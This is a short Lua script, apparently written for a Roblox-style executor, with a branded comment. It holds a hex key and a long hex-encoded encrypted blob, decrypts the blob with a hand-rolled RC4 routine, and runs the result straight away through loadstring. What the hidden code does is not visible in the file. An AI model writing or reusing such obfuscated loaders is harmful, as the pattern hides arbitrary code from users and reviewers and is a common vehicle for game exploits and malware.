--[[ ⚓ El Capitan on top ]]
local k="898370e9077835a9211a2a59a7414d88a57444d0d8a60cbf1ae5c2274cd7ace2"
local d="597f39a20e8ba0eca1c08407d12e6526e42be23d9aae46ce390a5a5061df8efe8fedafa6ab082919b999ad429dcc6574fcb3657e8a133431364c4de1f53636cbc3c3a49f5c5793efe156357af170859d2b0435a605f11d579b49a5ef3c93bf87cee526ae08ec9bb2cdf28a66e7a97c353c5cf470246ffe48459af4bf98e938833dfe9ca3788497f9e45b37e2eea773499fe6f1e40f4f2e0b1d19c86827317271f60e8d50badcd5484384fc01c0a5f4571709b33677427d8b8a05bc063bcc87ff8f3812bb288165f9f38974e8d08756d168f14fb8e1e847cfb11343983e5894f741870c5599b9462c08ab44f845438f1b045a7dabc61d8c6d1d1d59a66823adb1eeeff67f0dc3a5582bda5a8e5c8a55a0969e8b397463d93aef7b31db0c1f80f3b813aa946078b6a88cc2727d0b59bc82e598a20a1173b43f399ba04dbc9bf7952b551c20dfe0f3461e06734b5437e981aa4ffa67c6f04f65c1ce491aebf4b9f27a7de6aba23c94844d12539eb03244359397a7db59ece577369dc024cd5e1275d01dab58ed881ee1424a7276246d927c3ad1f970ea6a5036f59fe0f92bf2a72a5f86243f7f62869cdf65170ccf98b518da21e92caf11ecfeefb050294466311dc5c9cf77e8fe61d03c027019fa19697103e20c7154e626432a2fa1e756e15914b89280ace819a43a8b1ae938ad25e34877b03bf4fa49"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
